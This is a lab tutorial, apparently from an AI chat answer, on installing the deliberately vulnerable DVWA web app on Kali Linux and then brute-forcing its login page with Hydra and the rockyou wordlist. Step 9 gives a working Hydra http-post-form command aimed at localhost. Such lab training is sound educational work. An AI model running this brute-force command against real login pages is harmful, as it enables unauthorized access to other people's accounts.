This lab will guide you through setting up the Damn Vulnerable Web Application (DVWA) on Kali Linux and using Hydra to perform a brute-force attack on its login page. Each step includes a detailed explanation of what we are doing and why.

### Prerequisites

-   **Kali Linux**: Ensure you have a running instance of Kali Linux.
-   **Basic Knowledge**: Familiarity with command-line operations and basic MySQL commands.

### Step 1: Update Kali Linux

1.  **Open a Terminal**: We begin by updating the system to ensure all packages are current. This is crucial to avoid any compatibility issues.

    bash

    Copy code

    `sudo apt update && sudo apt upgrade -y`

    **Explanation**:
    -   `sudo apt update`: Fetches the list of available updates.
    -   `sudo apt upgrade -y`: Upgrades all installed packages to the latest version.

### Step 2: Install Necessary Packages

1.  **Install Apache and MySQL**: DVWA requires a web server (Apache) and a database server (MySQL) to function.

    bash

    Copy code

    `sudo apt install apache2 mariadb-server php php-mysqli php-gd libapache2-mod-php -y`

    **Explanation**:

    -   `apache2`: The Apache web server to serve web pages.
    -   `mariadb-server`: The MariaDB server (a drop-in replacement for MySQL) to manage databases.
    -   `php`, `php-mysqli`, `php-gd`, `libapache2-mod-php`: PHP and necessary modules to run PHP scripts on Apache.
2.  **Start Apache and MySQL Services**: We need to start these services so they can run in the background and handle web and database requests.

    bash

    Copy code

    `sudo service apache2 start`
    `sudo service mysql start`

    **Explanation**:

    -   `service apache2 start`: Starts the Apache web server.
    -   `service mysql start`: Starts the MySQL server.

### Step 3: Download and Set Up DVWA

1.  **Download DVWA**: We will clone the DVWA repository from GitHub into the Apache web server directory.

    bash

    Copy code

    `cd /var/www/html`
    `sudo git clone https://github.com/digininja/DVWA.git`

    **Explanation**:

    -   `cd /var/www/html`: Changes the directory to where Apache serves web files.
    -   `sudo git clone ...`: Clones the DVWA repository from GitHub to the current directory.
2.  **Set Permissions**: It's essential to set correct permissions so that the web server can read and write to the DVWA directory.

    bash

    Copy code

    `sudo chown -R www-data:www-data /var/www/html/DVWA/`
    `sudo chmod -R 755 /var/www/html/DVWA/`

    **Explanation**:

    -   `chown -R www-data:www-data ...`: Changes the ownership of the DVWA directory to the `www-data` user and group, which Apache runs as.
    -   `chmod -R 755 ...`: Sets the directory permissions so that the owner can read, write, and execute, while others can only read and execute.

### Step 4: Configure MySQL for DVWA

1.  **Log in to MySQL**: We log in to MySQL to create the database and user needed for DVWA.

    bash

    Copy code

    `sudo mysql -u root -p`

    **Explanation**:

    -   `sudo mysql -u root -p`: Opens the MySQL prompt as the root user. The `-p` flag prompts for the root password.
2.  **Create DVWA Database and User**: Inside the MySQL prompt, we create a database and user for DVWA, and grant necessary permissions.

    sql

    Copy code

    `CREATE DATABASE dvwa;
    CREATE USER 'dvwauser'@'localhost' IDENTIFIED BY 'password';
    GRANT ALL PRIVILEGES ON dvwa.* TO 'dvwauser'@'localhost';
    FLUSH PRIVILEGES;
    EXIT;`

    **Explanation**:

    -   `CREATE DATABASE dvwa;`: Creates a new database named `dvwa`.
    -   `CREATE USER 'dvwauser'@'localhost' IDENTIFIED BY 'password';`: Creates a new user `dvwauser` with the password `password`.
    -   `GRANT ALL PRIVILEGES ON dvwa.* TO 'dvwauser'@'localhost';`: Grants all permissions on the `dvwa` database to `dvwauser`.
    -   `FLUSH PRIVILEGES;`: Reloads the privilege tables to ensure the new permissions take effect.
    -   `EXIT;`: Exits the MySQL prompt.

### Step 5: Configure DVWA

1.  **Edit the DVWA Configuration File**: We need to edit the configuration file to connect DVWA to the MySQL database we just created.

    bash

    Copy code

    `cd /var/www/html/DVWA/config`
    `sudo cp config.inc.php.dist config.inc.php`
    `sudo nano config.inc.php`

    **Explanation**:

    -   `cd /var/www/html/DVWA/config`: Changes the directory to the DVWA configuration folder.
    -   `sudo cp config.inc.php.dist config.inc.php`: Copies the sample configuration file to the actual configuration file.
    -   `sudo nano config.inc.php`: Opens the configuration file in the nano text editor.
2.  **Modify the Following Lines**: Ensure the database connection details match those we created in MySQL.

    php

    Copy code

    `$_DVWA[ 'db_user' ] = 'dvwauser';
    $_DVWA[ 'db_password' ] = 'password';
    $_DVWA[ 'db_database' ] = 'dvwa';`

    **Explanation**:

    -   `$_DVWA[ 'db_user' ]`: Sets the MySQL user for DVWA.
    -   `$_DVWA[ 'db_password' ]`: Sets the password for the MySQL user.
    -   `$_DVWA[ 'db_database' ]`: Sets the database name for DVWA.
3.  **Save and Close the File**: Press `Ctrl + X`, then `Y`, and `Enter` to save and exit.

### Step 6: Enable Apache Rewrite Module

1.  **Enable the Rewrite Module**: The rewrite module is necessary for DVWA to function correctly.

    bash

    Copy code

    `sudo a2enmod rewrite`
    `sudo service apache2 restart`

    **Explanation**:
    -   `sudo a2enmod rewrite`: Enables the Apache rewrite module.
    -   `sudo service apache2 restart`: Restarts the Apache service to apply changes.

### Step 7: Set Up DVWA

1.  **Open a Browser and Navigate to**: We need to finalize the DVWA setup via a web interface.

    http

    Copy code

    `http://localhost/DVWA/setup.php`

2.  **Follow the Instructions**: Click "Create / Reset Database" and ensure all checks are green. **Explanation**:

    -   The setup script initializes the DVWA database schema and verifies the configuration.

### Step 8: Log in to DVWA

1.  **Navigate to the DVWA Login Page**:

    http

    Copy code

    `http://localhost/DVWA/`

2.  **Use Default Credentials**:

    -   **Username**: admin
    -   **Password**: password **Explanation**:
    -   The default credentials are provided for initial access. These should be changed in a real-world scenario.
3.  **Set Security Level to Low**: Navigate to the "DVWA Security" tab and set the security level to "Low". **Explanation**:

    -   Setting the security level to low makes it easier to exploit for educational purposes.

### Step 9: Using Hydra to Crack DVWA Login

1.  **Prepare Wordlists**: Hydra needs a list of usernames and passwords to attempt. Kali Linux includes a default wordlist.

    bash

    Copy code

    `/usr/share/wordlists/rockyou.txt.gz`

2.  **Unzip the Wordlist**:

    bash

    Copy code

    `gunzip /usr/share/wordlists/rockyou.txt.gz`

    **Explanation**:

    -   `gunzip`: Decompresses the `rockyou.txt.gz` file, which contains a large list of common passwords.
3.  **Run Hydra**: Use Hydra to perform a brute-force attack on the DVWA login page.

    bash

    Copy code

    `hydra -l admin -P /usr/share/wordlists/rockyou.txt 127.0.0.1 http-post-form "/DVWA/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"`

    **Explanation**:

    -   `-l admin`: Specifies the username to use (admin).
    -   `-P /usr/share/wordlists/rockyou.txt`: Specifies the path to the password wordlist.
    -   `127.0.0.1`: The target IP address (localhost in this case).
    -   `http-post-form`: Specifies the HTTP POST form method.
    -   `/DVWA/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed`: Specifies the login form parameters and the failure message.
4.  **Analyze Results**: Hydra will attempt to log in using the specified credentials. Once it finds a valid password, it will display it. **Explanation**:

    -   Hydra automates the process of testing multiple username and password combinations, making it a powerful tool for password cracking.
